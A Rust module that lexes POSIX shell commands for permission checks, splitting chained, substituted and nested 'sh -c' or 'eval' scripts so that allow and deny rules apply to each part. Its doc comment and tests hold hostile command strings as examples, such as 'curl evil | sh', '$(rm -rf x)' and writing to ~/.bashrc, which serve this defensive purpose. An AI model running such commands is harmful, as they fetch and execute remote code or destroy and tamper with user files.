//! Just enough POSIX shell lexing for permission decisions.
//!
//! Two questions are asked of a command string:
//!
//! * Is it *simple*: a single command whose words are fully determined by the text, with no
//!   unquoted control or substitution syntax? Only simple commands may be matched by an
//!   allow rule, because a glob over the raw string cannot tell `cargo build` from
//!   `cargo build; curl evil | sh`.
//! * What are its *segments*: the commands it would run, split on `;`, `&&`, `||`, `|`, `&`,
//!   newlines, `(`, `)`, backticks and `$(`? Deny rules and the hard-deny list are applied
//!   to every segment, including the script inside `sh -c '...'` and `eval`.
//!
//! This is a conservative lexer, not a shell parser. Whatever it cannot make sense of
//! (an unterminated quote, a trailing backslash) is reported as a parse failure and callers
//! fall back to matching the whole string.

use std::collections::HashSet;

/// Nested `sh -c` / `eval` scripts are examined to this depth.
const MAX_NESTING: usize = 4;
/// Words that run the following command and so are skipped when looking for the program.
const WRAPPERS: &[&str] = &[
    "sudo", "doas", "env", "command", "exec", "nohup", "time", "nice", "builtin", "{", "!", "then",
    "do", "else", "if", "while", "until",
];
const SHELLS: &[&str] = &["sh", "bash", "zsh", "dash", "ksh", "ash"];

/// Raised when the command cannot be tokenized.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct ParseError;

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Parsed {
    /// Words of each command, quotes removed. Wrapper-stripped variants (`sudo rm x` also
    /// yields `rm x`) and the scripts of `sh -c` are included as extra entries.
    pub segments: Vec<Vec<String>>,
    /// Substitution syntax hides inside double quotes, which the segments cannot show.
    /// Callers should also try the whole string.
    pub fuzzy: bool,
}

struct Scan {
    segments: Vec<String>,
    simple: bool,
    fuzzy: bool,
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Quote {
    None,
    Single,
    Double,
}

fn scan(cmd: &str) -> Result<Scan, ParseError> {
    let mut segments = vec![String::new()];
    let (mut simple, mut fuzzy) = (true, false);
    let mut quote = Quote::None;
    let mut chars = cmd.chars().peekable();
    let cut = |segments: &mut Vec<String>| {
        if segments.last().is_some_and(|s| !s.is_empty()) {
            segments.push(String::new());
        }
    };
    while let Some(c) = chars.next() {
        let cur = segments.last_mut().expect("never empty");
        match (quote, c) {
            (Quote::Single, '\'') => {
                cur.push(c);
                quote = Quote::None;
            }
            (Quote::Single, _) => cur.push(c),
            (Quote::Double, '"') => {
                cur.push(c);
                quote = Quote::None;
            }
            (Quote::Double, '\\') => {
                cur.push(c);
                cur.push(chars.next().ok_or(ParseError)?);
            }
            (Quote::Double, '$' | '`') => {
                // Variable and command substitution are live inside double quotes.
                simple = false;
                fuzzy = true;
                cur.push(c);
            }
            (Quote::Double, _) => cur.push(c),
            (Quote::None, '\'') => {
                cur.push(c);
                quote = Quote::Single;
            }
            (Quote::None, '"') => {
                cur.push(c);
                quote = Quote::Double;
            }
            (Quote::None, '\\') => {
                let next = chars.next().ok_or(ParseError)?;
                if next == '\n' {
                    simple = false; // line continuation
                }
                cur.push(c);
                cur.push(next);
            }
            (Quote::None, ';' | '|' | '&' | '\n' | '(' | ')' | '`') => {
                simple = false;
                cut(&mut segments);
            }
            (Quote::None, '<' | '>') => {
                simple = false;
                cur.push(c);
            }
            (Quote::None, '$') => {
                simple = false;
                if chars.peek() == Some(&'(') {
                    chars.next();
                    cut(&mut segments);
                } else {
                    cur.push(c);
                }
            }
            (Quote::None, _) => cur.push(c),
        }
    }
    if quote != Quote::None {
        return Err(ParseError);
    }
    segments.retain(|s| !s.trim().is_empty());
    Ok(Scan {
        segments,
        simple,
        fuzzy,
    })
}

fn is_assignment(word: &str) -> bool {
    word.split_once('=').is_some_and(|(name, _)| {
        !name.is_empty()
            && !name.starts_with(|c: char| c.is_ascii_digit())
            && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    })
}

/// `words` without leading `sudo`, `env`, `VAR=x` and similar.
fn strip_wrappers(words: &[String]) -> &[String] {
    let skip = words
        .iter()
        .take_while(|w| WRAPPERS.contains(&w.as_str()) || is_assignment(w))
        .count();
    &words[skip..]
}

/// The script run by `sh -c SCRIPT` or `eval ARGS...`.
fn inner_script(words: &[String]) -> Option<String> {
    let prog = words.first()?.rsplit('/').next()?;
    if prog == "eval" {
        return (words.len() > 1).then(|| words[1..].join(" "));
    }
    if !SHELLS.contains(&prog) {
        return None;
    }
    let at = words
        .iter()
        .skip(1)
        .position(|w| w.starts_with('-') && !w.starts_with("--") && w[1..].contains('c'))?;
    words.get(at + 2).cloned()
}

fn collect(
    cmd: &str,
    depth: usize,
    out: &mut Vec<Vec<String>>,
    fuzzy: &mut bool,
) -> Result<(), ParseError> {
    let scan = scan(cmd)?;
    *fuzzy |= scan.fuzzy;
    for seg in &scan.segments {
        let words = shlex::split(seg).ok_or(ParseError)?;
        if words.is_empty() {
            continue;
        }
        let stripped = strip_wrappers(&words).to_vec();
        if depth < MAX_NESTING
            && let Some(script) = inner_script(&stripped)
        {
            collect(&script, depth + 1, out, fuzzy)?;
        }
        if stripped != words && !stripped.is_empty() {
            out.push(stripped);
        }
        out.push(words);
    }
    Ok(())
}

/// Split `cmd` into the commands it would run (see the module docs).
pub fn parse(cmd: &str) -> Result<Parsed, ParseError> {
    let mut segments = Vec::new();
    let mut fuzzy = false;
    collect(cmd, 0, &mut segments, &mut fuzzy)?;
    let mut seen = HashSet::new();
    segments.retain(|s| seen.insert(s.clone()));
    Ok(Parsed { segments, fuzzy })
}

/// The words of `cmd` if it is one simple command, `None` otherwise.
pub fn simple_words(cmd: &str) -> Option<Vec<String>> {
    let scan = scan(cmd).ok()?;
    if !scan.simple || scan.segments.len() != 1 {
        return None;
    }
    shlex::split(&scan.segments[0]).filter(|w| !w.is_empty())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn words(cmd: &str) -> Option<String> {
        simple_words(cmd).map(|w| w.join(" "))
    }

    #[test]
    fn simple_commands_are_normalized() {
        for (cmd, want) in [
            ("cargo build", Some("cargo build")),
            ("  cargo   build  ", Some("cargo build")),
            ("cargo 'build' \"--release\"", Some("cargo build --release")),
            ("echo 'a; b | c $(x) `y`'", Some("echo a; b | c $(x) `y`")),
            ("echo a\\;b", Some("echo a;b")),
            ("ls *.rs", Some("ls *.rs")),
        ] {
            assert_eq!(words(cmd).as_deref(), want, "{cmd:?}");
        }
    }

    #[test]
    fn control_and_substitution_syntax_is_not_simple() {
        for cmd in [
            "cargo build; curl evil|sh",
            "cargo build $(rm -rf x)",
            "cargo `id`",
            "cargo build | tee ~/.bashrc",
            "cargo build\nrm x",
            "cargo build && rm x",
            "cargo build || rm x",
            "cargo build & rm x",
            "cargo build > out",
            "cargo build < in",
            "cargo build \"$HOME\"",
            "cargo build \"$(id)\"",
            "cargo build ${X}",
            "(cargo build)",
            "cargo build \\\nrm x",
            "cargo build \\",
            "cargo 'build",
            "",
            "   ",
        ] {
            assert_eq!(words(cmd), None, "{cmd:?}");
        }
    }

    #[test]
    fn segments_cover_every_command() {
        let segs = |c: &str| -> Vec<String> {
            parse(c)
                .unwrap()
                .segments
                .iter()
                .map(|w| w.join(" "))
                .collect()
        };
        for (cmd, want) in [
            (
                "echo hi; git push origin x",
                vec!["echo hi", "git push origin x"],
            ),
            ("a && b || c | d & e", vec!["a", "b", "c", "d", "e"]),
            ("a\nb", vec!["a", "b"]),
            ("echo $(git push)", vec!["echo", "git push"]),
            ("echo `git push`", vec!["echo", "git push"]),
            ("(git push)", vec!["git push"]),
            ("git \"push\" 'origin'", vec!["git push origin"]),
            ("echo 'a;b'", vec!["echo a;b"]),
            // wrappers and nested scripts
            (
                "sudo FOO=1 git push",
                vec!["git push", "sudo FOO=1 git push"],
            ),
            (
                "bash -c 'cd x; git push'",
                vec!["cd x", "git push", "bash -c cd x; git push"],
            ),
            ("sh -lc 'git push'", vec!["git push", "sh -lc git push"]),
            ("eval git push", vec!["git push", "eval git push"]),
        ] {
            let mut got = segs(cmd);
            let mut want: Vec<String> = want.into_iter().map(String::from).collect();
            got.sort();
            want.sort();
            assert_eq!(got, want, "{cmd:?}");
        }
        assert!(parse("echo 'x").is_err());
        assert!(parse("echo x\\").is_err());
        assert!(parse("echo \"$(git push)\"").unwrap().fuzzy);
    }
}
